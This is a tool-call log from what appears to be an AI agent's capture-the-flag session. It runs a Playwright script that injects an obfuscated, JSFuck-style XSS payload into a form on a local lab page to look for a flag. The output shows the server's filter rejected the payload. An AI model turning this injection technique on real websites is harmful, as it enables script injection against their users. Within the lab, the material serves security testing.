# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Call ID**: 3MomzT2eqcnw72rsrVMRyB9fcly
- **Identifier**: run_bracket_xss

## Parameters

### Parsed Parameters (YAML)

``````````yaml
accepted-exit-codes: "0"
accepted_exit_codes: ""
command: |-
    cat > /tmp/jsf/run4.js <<'EOF'
    const { chromium } = require('playwright-core');
    const fs = require('fs');
    (async () => {
      const payload = fs.readFileSync('/tmp/jsf/payload.txt','utf8');
      const value = '";[' + payload + '][0]();//';
      const browser = await chromium.launch({ headless: true, args:['--no-sandbox','--disable-dev-shm-usage'] });
      const page = await browser.newPage();
      let dialogMsg = null;
      page.on('dialog', async d => { dialogMsg = d.message(); await d.accept(); });
      page.on('pageerror', e => console.log('[pageerror]', String(e).slice(0,300)));
      await page.goto('http://127.0.0.1:32775/page', { waitUntil: 'load' });
      await page.fill('textarea[name=name]', value);
      await Promise.all([
        page.waitForNavigation({ waitUntil: 'load', timeout: 15000 }).catch(()=>{}),
        page.click('input[type=submit]')
      ]);
      await page.waitForTimeout(2000);
      const html = await page.evaluate(() => document.documentElement.outerHTML);
      const flag = html.match(/flag\{[^}]*\}/);
      const errImg = html.match(/new_umbrella|error_umbrella/);
      console.log('DIALOG:', dialogMsg);
      console.log('IMG:', errImg ? errImg[0] : 'none');
      console.log('FLAG:', flag ? flag[0] : 'not found');
      console.log('BODY:', (await page.evaluate(() => document.body.innerText)).slice(0,200));
      await browser.close();
    })().catch(e => { console.error('ERR', e.message); process.exit(1); });
    EOF
    cd /tmp/jsf && node run4.js
runtime_id: 81c9baf3-8394-4bc3-86c8-7c8601a49b9a
shell: ""
timeout: 60
``````````

## Execution Result Preview

``````````
RESULT:
{
  "accepted_exit_codes": [
    0
  ],
  "duration_ms": 5154,
  "exit_code": 0,
  "exit_code_accepted": true,
  "exit_code_available": true,
  "process_completed": true,
  "process_started": true,
  "shell": "bash",
  "termination_reason": "exit",
  "timed_out": false
}

OBSERVATIONS:
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 60 seconds timeout
[info] Stdout(stream):
DIALOG: null
IMG: none
FLAG: not found
BODY: Sorry you can't use: '0'


";[(![]+[])[+!+[]]+(![]+[])[!+[]+!+[]]+(!![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+!+[]]+(!![]+[])[+[]]+(![]+[][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(!![]+

[info] Process observation complete in 5154ms: exit_code=0, exit_code_available=true, accepted=true, timed_out=false


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/11_session_20261130_81c9b/task_react-http12700132775the_main_goal_i-3MokqZ2E/tool_calls/31_bash_run_bracket_xss/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/11_session_20261130_81c9b/task_react-http12700132775the_main_goal_i-3MokqZ2E/tool_calls/31_bash_run_bracket_xss/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/11_session_20261130_81c9b/task_react-http12700132775the_main_goal_i-3MokqZ2E/tool_calls/31_bash_run_bracket_xss/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/11_session_20261130_81c9b/task_react-http12700132775the_main_goal_i-3MokqZ2E/tool_calls/31_bash_run_bracket_xss/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/11_session_20261130_81c9b/task_react-http12700132775the_main_goal_i-3MokqZ2E/tool_calls/31_bash_run_bracket_xss/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/11_session_20261130_81c9b/task_react-http12700132775the_main_goal_i-3MokqZ2E/tool_calls/31_bash_run_bracket_xss/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/11_session_20261130_81c9b/task_react-http12700132775the_main_goal_i-3MokqZ2E/tool_calls/31_bash_run_bracket_xss/manifest.json)
